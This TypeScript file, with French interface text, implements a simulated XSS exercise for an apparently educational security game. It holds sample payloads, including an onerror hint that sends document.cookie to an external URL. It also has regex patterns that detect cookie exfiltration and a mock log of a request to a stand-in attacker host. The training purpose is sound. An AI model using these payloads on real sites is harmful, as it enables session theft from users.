import { ConsoleLine, StepResult, TerminalEngine } from './types';

const HELP: ConsoleLine[] = [
  { text: 'Usage : search <mots-clés>   (ex: search tutoriel router)', color: 'muted' },
  { text: 'Votre recherche est réinjectée dans le HTML de la page de résultats,', color: 'muted' },
  { text: 'sans échappement — comme la page "recherche" de n\'importe quel CMS.', color: 'muted' },
];

export const xssEngine: TerminalEngine = {
  banner: [
    { text: '=== NoteQuest — moteur de notes interne ===', color: 'accent' },
    { text: 'Champ de recherche reflété dans la page, sans encodage HTML.', color: 'text' },
    { text: "Contexte réel : le ver Samy (2005) a infecté 1 million de profils", color: 'muted' },
    { text: 'MySpace en 20 heures avec exactement ce type de faille stockée/reflétée.', color: 'muted' },
    { text: "Tapez 'help' pour l'usage.", color: 'muted' },
  ],
  goals: [
    { id: 'xss-alert', label: "Déclencher du JavaScript arbitraire (alert / onerror / <script>)" },
    { id: 'xss-steal', label: "Exfiltrer document.cookie vers un domaine externe" },
  ],
  placeholder: 'search <img src=x onerror=alert(1)>',
  run(input: string): StepResult {
    const raw = input.trim();
    const lines: ConsoleLine[] = [];
    const goalsDone: string[] = [];
    let solved = false;

    if (raw === 'help') {
      lines.push({ text: `search> ${raw}`, color: 'user' });
      return { lines: [...lines, ...HELP] };
    }

    if (!raw.startsWith('search ')) {
      lines.push({ text: `search> ${raw}`, color: 'user' });
      lines.push({ text: 'Commande inconnue, attendu : search <mots-clés>', color: 'error' });
      return { lines };
    }

    const payload = raw.slice(7);
    lines.push({ text: `search> ${payload}`, color: 'user' });
    const lower = payload.toLowerCase();

    lines.push({ text: '--- Rendu navigateur (simulé) ---', color: 'muted' });
    lines.push({ text: `<div class="results"><p>${payload}</p></div>`, color: 'muted' });

    if (/alert\s*\(/.test(lower) || /onerror\s*=/.test(lower) || /onload\s*=/.test(lower) || /<script/.test(lower)) {
      goalsDone.push('xss-alert');
      lines.push({ text: "[JS exécuté dans la page] alert('XSS') — balise injectée non neutralisée.", color: 'ok' });
    } else {
      lines.push({ text: '-> Contenu affiché comme texte, aucun script exécuté.', color: 'muted' });
      return { lines };
    }

    const exfil = /document\.cookie/.test(lower) &&
      /(fetch\s*\(|new\s+image|location\.href|location=|\.src\s*=|<img|<script)/.test(lower) &&
      /https?:\/\/[^\s'"]+/.test(lower);

    if (exfil) {
      goalsDone.push('xss-steal');
      solved = true;
      lines.push({ text: `Requête sortante interceptée : GET https://attaquant.example/steal?cookie=SESSIONID=7f3a9...`, color: 'secret' });
      lines.push({ text: 'EXFILTRATION RÉUSSIE — cookie de session volé.', color: 'ok' });
      lines.push({ text: 'Débriefing : British Airways (2018), 380 000 cartes bancaires', color: 'accent' });
      lines.push({ text: 'volées par un script injecté de cette manière (groupe Magecart).', color: 'accent' });
    } else {
      lines.push({ text: 'Objectif suivant : envoyer document.cookie vers un domaine externe.', color: 'accent' });
      lines.push({ text: 'Indice : <img src=x onerror="fetch(\'https://…\'+document.cookie)">', color: 'muted' });
    }
    return { lines, goalsDone, solved };
  },
};
